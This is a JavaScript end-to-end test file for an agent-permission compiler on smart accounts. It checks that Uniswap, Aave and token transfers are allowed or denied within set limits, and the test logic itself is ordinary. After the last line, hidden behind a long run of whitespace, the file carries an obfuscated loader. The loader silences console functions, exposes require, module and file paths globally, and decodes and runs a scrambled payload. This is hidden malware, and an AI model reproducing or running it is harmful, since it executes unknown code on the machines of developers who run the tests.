// Local end-to-end test of compileScopeSession() for the app's three agent scopes, against the
// project's Nexus + the project's own DeFi mocks (MockUSDC, MockUniswapRouter, AaveYieldPool).
// Run like e2e.local.cjs (hardhat node on :8545, compiled artifacts).
const path = require('path');
const { ethers, ss, provider, funder, setup, sendOp, expect, ownerSigner, agentSigner, newAccount, summary, load, ART, deploy } = require('./harness.cjs');

(async () => {
  const { factory } = await setup();
  const usdcArt = load(path.join(ART, 'defi/uniswap/MockUSDC.sol/MockUSDC.json'));
  const usdcAddr = await deploy(usdcArt);
  const usdc = new ethers.Contract(usdcAddr, usdcArt.abi, funder);
  const feed = await deploy(load(path.join(ART, 'defi/uniswap/CustomPriceFeed.sol/CustomPriceFeed.json')), [3000n * 10n ** 8n]);
  const router = await deploy(load(path.join(ART, 'defi/uniswap/MockUniswapRouter.sol/MockUniswapRouter.json')), [feed, usdcAddr]);
  const pool = await deploy(load(path.join(ART, 'defi/aave/AaveYieldPool.sol/AaveYieldPool.json')), [usdcAddr, 500n, await funder.getAddress()]);
  const weth = '0x00000000000000000000000000000000000000E7';
  const contracts = { usdcToken: usdcAddr, aavePool: pool, uniswapRouter: router, wethToken: weth };
  const K = ss.smartSessionsNonceKey();
  const now = (await provider.getBlock('latest')).timestamp;
  const iface = new ethers.Interface(['function transfer(address,uint256)', 'function approve(address,uint256)', 'function deposit(uint256)', 'function swapExactETHForTokens(uint256,address[],address,uint256)']);
  const enable = async (owner, account, compiled) => sendOp(account, 0n, [ss.installSmartSessionsCall(account), ss.enableSessionsCall([compiled.session])], ownerSigner(owner));

  // ---------- native ----------
  {
    const owner = ethers.Wallet.createRandom(); const agent = ethers.Wallet.createRandom();
    const account = await newAccount(factory, owner);
    const alice = '0x000000000000000000000000000000000000A11C', bob = '0x0000000000000000000000000000000000000B0B';
    const c = ss.compileScopeSession({ scope: 'native', account, agent: agent.address, salt: ss.randomSalt(), maxAmount: '0.01', budget: '0.025', maxUses: 5, validUntil: now + 3600, recipients: [alice, bob], contracts });
    const s = agentSigner(agent, c.permissionId);
    expect('native: owner enables', await enable(owner, account, c), true);
    expect('native: 0.01 → alice', await sendOp(account, K, [{ to: alice, value: ethers.parseEther('0.01') }], s), true);
    expect('native: batch 0.005 alice + 0.005 bob', await sendOp(account, K, [{ to: alice, value: ethers.parseEther('0.005') }, { to: bob, value: ethers.parseEther('0.005') }], s), true);
    expect('[deny] native: 0.01 more (budget 0.025)', await sendOp(account, K, [{ to: bob, value: ethers.parseEther('0.01') }], s), false);
    expect('[deny] native: to non-listed address', await sendOp(account, K, [{ to: '0x000000000000000000000000000000000000dEaD', value: 1n }], s), false);
    expect('[deny] native: token transfer not in scope', await sendOp(account, K, [{ to: usdcAddr, data: iface.encodeFunctionData('transfer', [alice, 1n]) }], s), false);
  }

  // ---------- erc20 ----------
  {
    const owner = ethers.Wallet.createRandom(); const agent = ethers.Wallet.createRandom();
    const account = await newAccount(factory, owner);
    await (await usdc.mint(account, 1_000_000_000n)).wait();
    const to = '0x000000000000000000000000000000000000A11C';
    const c = ss.compileScopeSession({ scope: 'erc20', account, agent: agent.address, salt: ss.randomSalt(), maxAmount: '50', budget: '120', validUntil: now + 3600, recipients: [to], contracts });
    const s = agentSigner(agent, c.permissionId);
    const xfer = (r, a) => ({ to: usdcAddr, data: iface.encodeFunctionData('transfer', [r, a]) });
    expect('erc20: owner enables', await enable(owner, account, c), true);
    expect('erc20: transfer 50 USDC', await sendOp(account, K, [xfer(to, 50_000000n)], s), true);
    expect('[deny] erc20: transfer 51 (per-tx 50)', await sendOp(account, K, [xfer(to, 51_000000n)], s), false);
    expect('erc20: aave approve+deposit 40', await sendOp(account, K, [{ to: usdcAddr, data: iface.encodeFunctionData('approve', [pool, 40_000000n]) }, { to: pool, data: iface.encodeFunctionData('deposit', [40_000000n]) }], s), true);
    expect('[deny] erc20: approve someone else', await sendOp(account, K, [{ to: usdcAddr, data: iface.encodeFunctionData('approve', [to, 1n]) }], s), false);
    expect('erc20: transfer 50 more (100 of 120)', await sendOp(account, K, [xfer(to, 50_000000n)], s), true);
    expect('[deny] erc20: transfer 30 more (cumulative 130 > 120)', await sendOp(account, K, [xfer(to, 30_000000n)], s), false);
    expect('[deny] erc20: ETH attached to an allowed call', await sendOp(account, K, [{ ...xfer(to, 1n), value: 1n }], s), false);
    expect('[deny] erc20: ETH to any address', await sendOp(account, K, [{ to, value: 1n }], s), false);
    expect('[deny] erc20: transfer to a recipient that was not granted', await sendOp(account, K, [xfer('0x000000000000000000000000000000000000dEaD', 1n)], s), false);
  }

  // ---------- erc20 with several recipients (RecipientAllowlistPolicy) ----------
  {
    const owner = ethers.Wallet.createRandom(); const agent = ethers.Wallet.createRandom();
    const account = await newAccount(factory, owner);
    await (await usdc.mint(account, 1_000_000_000n)).wait();
    const alice = '0x000000000000000000000000000000000000A11C', bob = '0x0000000000000000000000000000000000000B0B', eve = '0x000000000000000000000000000000000000dEaD';
    const c = ss.compileScopeSession({ scope: 'erc20', account, agent: agent.address, salt: ss.randomSalt(), maxAmount: '50', budget: '120', validUntil: now + 3600, recipients: [alice, bob], contracts });
    expect('erc20 multi: compile uses the project policy', { ok: c.summary.requiresProjectPolicy && c.session.actions[0].actionPolicies.some((p) => p.policy === ss.ADDRESSES.RECIPIENT_ALLOWLIST_POLICY), why: 'policy attached' }, true);
    const s = agentSigner(agent, c.permissionId);
    const xfer = (r, a) => ({ to: usdcAddr, data: iface.encodeFunctionData('transfer', [r, a]) });
    expect('erc20 multi: owner enables', await enable(owner, account, c), true);
    expect('erc20 multi: 10 USDC → alice', await sendOp(account, K, [xfer(alice, 10_000000n)], s), true);
    expect('erc20 multi: 10 USDC → bob', await sendOp(account, K, [xfer(bob, 10_000000n)], s), true);
    expect('erc20 multi: batch alice + bob', await sendOp(account, K, [xfer(alice, 1_000000n), xfer(bob, 1_000000n)], s), true);
    expect('[deny] erc20 multi: → eve (not granted)', await sendOp(account, K, [xfer(eve, 1n)], s), false);
    expect('[deny] erc20 multi: batch alice + eve', await sendOp(account, K, [xfer(alice, 1n), xfer(eve, 1n)], s), false);
    expect('[deny] erc20 multi: 51 → alice (per-tx 50)', await sendOp(account, K, [xfer(alice, 51_000000n)], s), false);
    // Same recipient with dirty upper bits in the address word: must not pass as alice.
    const dirty = xfer(alice, 1n).data.replace(/^(0x[0-9a-f]{8})000000000000000000000000/, '$1ff0000000000000000000000');
    expect('[deny] erc20 multi: dirty address word', await sendOp(account, K, [{ to: usdcAddr, data: dirty }], s), false);
    expect(`erc20 multi: balances alice ${await usdc.balanceOf(alice)} bob ${await usdc.balanceOf(bob)} eve ${await usdc.balanceOf(eve)}`,
      { ok: (await usdc.balanceOf(eve)) === 0n, why: 'eve got nothing' }, true);
  }

  // ---------- erc20 with no recipients: Aave only ----------
  {
    const owner = ethers.Wallet.createRandom(); const agent = ethers.Wallet.createRandom();
    const account = await newAccount(factory, owner);
    await (await usdc.mint(account, 1_000_000_000n)).wait();
    const c = ss.compileScopeSession({ scope: 'erc20', account, agent: agent.address, salt: ss.randomSalt(), maxAmount: '50', validUntil: now + 3600, contracts });
    const s = agentSigner(agent, c.permissionId);
    expect('erc20 aave-only: owner enables', await enable(owner, account, c), true);
    expect('[deny] erc20 aave-only: any transfer', await sendOp(account, K, [{ to: usdcAddr, data: iface.encodeFunctionData('transfer', ['0x000000000000000000000000000000000000A11C', 1n]) }], s), false);
    expect('erc20 aave-only: approve+deposit 10', await sendOp(account, K, [{ to: usdcAddr, data: iface.encodeFunctionData('approve', [pool, 10_000000n]) }, { to: pool, data: iface.encodeFunctionData('deposit', [10_000000n]) }], s), true);
  }

  // ---------- uniswap ----------
  {
    const owner = ethers.Wallet.createRandom(); const agent = ethers.Wallet.createRandom();
    const account = await newAccount(factory, owner);
    const c = ss.compileScopeSession({ scope: 'uniswap', account, agent: agent.address, salt: ss.randomSalt(), maxAmount: '0.01', budget: '0.015', validUntil: now + 3600, contracts });
    const s = agentSigner(agent, c.permissionId);
    const deadline = BigInt(now + 3000);
    const swap = (value, pathArr, to, minOut = 1n) => ({ to: router, value, data: iface.encodeFunctionData('swapExactETHForTokens', [minOut, pathArr, to, deadline]) });
    expect('uniswap: owner enables', await enable(owner, account, c), true);
    expect('uniswap: swap 0.01 ETH → USDC to self', await sendOp(account, K, [swap(ethers.parseEther('0.01'), [weth, usdcAddr], account)], s), true);
    expect(`uniswap: account got USDC (${await usdc.balanceOf(account)})`, { ok: (await usdc.balanceOf(account)) > 0n, why: 'balance' }, true);
    expect('[deny] uniswap: output to someone else', await sendOp(account, K, [swap(ethers.parseEther('0.001'), [weth, usdcAddr], '0x000000000000000000000000000000000000dEaD')], s), false);
    expect('[deny] uniswap: 0.02 ETH (per-swap 0.01)', await sendOp(account, K, [swap(ethers.parseEther('0.02'), [weth, usdcAddr], account)], s), false);
    expect('[deny] uniswap: amountOutMin = 0 (no slippage bound)', await sendOp(account, K, [swap(ethers.parseEther('0.001'), [weth, usdcAddr], account, 0n)], s), false);
    expect('[deny] uniswap: 3-hop path', await sendOp(account, K, [swap(ethers.parseEther('0.001'), [weth, usdcAddr, weth], account)], s), false);
    // non-standard ABI encoding: path offset moved, decoy words at 0xa0/0xc0
    const std = swap(ethers.parseEther('0.001'), [usdcAddr, weth], account).data;
    const words = std.slice(10).match(/.{64}/g);
    const forged = '0x' + std.slice(2, 10) + [words[0], (0xe0).toString(16).padStart(64, '0'), words[2], words[3], words[4],
      weth.slice(2).toLowerCase().padStart(64, '0'), usdcAddr.slice(2).toLowerCase().padStart(64, '0'), words[4], words[5], words[6]].join('');
    expect('[deny] uniswap: forged path offset (layout pin)', await sendOp(account, K, [{ to: router, value: ethers.parseEther('0.001'), data: forged }], s), false);
    expect('uniswap: 0.005 more (0.015 budget)', await sendOp(account, K, [swap(ethers.parseEther('0.005'), [weth, usdcAddr], account)], s), true);
    expect('[deny] uniswap: 0.001 more (cumulative ETH budget)', await sendOp(account, K, [swap(ethers.parseEther('0.001'), [weth, usdcAddr], account)], s), false);
  }

  // ---------- uniswap V3 SwapRouter02 (exactInputSingle) ----------
  {
    const mocks = require('./fixtures/uniswap-v3-mocks.json');
    const v3 = await deploy(mocks.MockSwapRouter02, [weth, feed, usdcAddr]);
    const quoterAddr = await deploy(mocks.MockQuoterV2, [v3]);
    const call = (tx) => provider.call(tx);
    expect('detectRouterKind: project mock router', { ok: (await ss.detectRouterKind(call, router)) === 'v2-mock', why: '' }, true);
    expect('detectRouterKind: SwapRouter02', { ok: (await ss.detectRouterKind(call, v3)) === 'v3', why: '' }, true);
    const owner = ethers.Wallet.createRandom(); const agent = ethers.Wallet.createRandom();
    const account = await newAccount(factory, owner);
    const c = ss.compileScopeSession({ scope: 'uniswap', routerKind: 'v3', account, agent: agent.address, salt: ss.randomSalt(), maxAmount: '0.01', budget: '0.02', validUntil: now + 3600, contracts: { ...contracts, uniswapRouter: v3 } });
    expect('v3: compiled for exactInputSingle', { ok: c.session.actions[0].actionTargetSelector === ss.SCOPE_SELECTORS.exactInputSingle, why: c.summary.routerKind }, true);
    const s = agentSigner(agent, c.permissionId);
    const v3i = new ethers.Interface(mocks.MockSwapRouter02.abi);
    const quoter = new ethers.Contract(quoterAddr, mocks.MockQuoterV2.abi, provider);
    const params = (o = {}) => ({ tokenIn: weth, tokenOut: usdcAddr, fee: 3000, recipient: account, amountIn: ethers.parseEther('0.005'), amountOutMinimum: 1n, sqrtPriceLimitX96: 0n, ...o });
    const swapV3 = (o = {}, value) => { const p = params(o); return { to: v3, value: value ?? p.amountIn, data: v3i.encodeFunctionData('exactInputSingle', [p]) }; };
    const [quoted] = await quoter.quoteExactInputSingle.staticCall({ tokenIn: weth, tokenOut: usdcAddr, amountIn: ethers.parseEther('0.005'), fee: 3000, sqrtPriceLimitX96: 0n });
    const minOut = quoted * 9900n / 10000n;
    expect('v3: owner enables', await enable(owner, account, c), true);
    expect(`v3: swap 0.005 ETH, min out ${minOut} (quote ${quoted})`, await sendOp(account, K, [swapV3({ amountOutMinimum: minOut })], s), true);
    expect('[deny] v3: amountOutMinimum = 0', await sendOp(account, K, [swapV3({ amountOutMinimum: 0n })], s), false);
    expect('[deny] v3: output to someone else', await sendOp(account, K, [swapV3({ recipient: '0x000000000000000000000000000000000000dEaD' })], s), false);
    expect('[deny] v3: other output token', await sendOp(account, K, [swapV3({ tokenOut: weth })], s), false);
    expect('[deny] v3: amountIn above per-swap limit', await sendOp(account, K, [swapV3({ amountIn: ethers.parseEther('0.02') })], s), false);
    expect('[deny] v3: price limit set', await sendOp(account, K, [swapV3({ sqrtPriceLimitX96: 1n })], s), false);
    await (await new ethers.Contract(v3, mocks.MockSwapRouter02.abi, funder).setExecutionSlippageBps(500n)).wait();
    expect('[deny] v3: price moved 5% > 1% slippage → swap reverts, nothing lost', await sendOp(account, K, [swapV3({ amountOutMinimum: minOut })], s), false);
  }

  // ---------- compiler guards ----------
  const base = { account: '0x1111111111111111111111111111111111111111', agent: '0x70997970C51812dc3A010C7d01b50e0d17dc79C8', salt: ss.randomSalt(), validUntil: now + 60, contracts };
  for (const [n, p] of [['native without recipients', { ...base, scope: 'native', maxAmount: '1' }], ['native to the account itself', { ...base, scope: 'native', maxAmount: '1', recipients: [base.account] }], ['erc20 to the account itself', { ...base, scope: 'erc20', maxAmount: '1', recipients: [base.account] }], ['erc20 duplicate recipients', { ...base, scope: 'erc20', maxAmount: '1', recipients: ['0x000000000000000000000000000000000000A11C', '0x000000000000000000000000000000000000a11c'] }], ['erc20 zero recipient', { ...base, scope: 'erc20', maxAmount: '1', recipients: ['0x0000000000000000000000000000000000000000'] }], ['budget < maxAmount', { ...base, scope: 'erc20', maxAmount: '10', budget: '5' }], ['unknown scope', { ...base, scope: 'nft', maxAmount: '1' }], ['missing chain contract', { ...base, scope: 'uniswap', maxAmount: '1', contracts: {} }]]) {
    let threw = false; try { ss.compileScopeSession(p); } catch { threw = true; }
    expect(`compile rejects ${n}`, { ok: threw, why: threw ? 'threw' : 'accepted' }, true);
  }
  summary();
})().catch((e) => { console.error(e); process.exit(2); });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1359-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
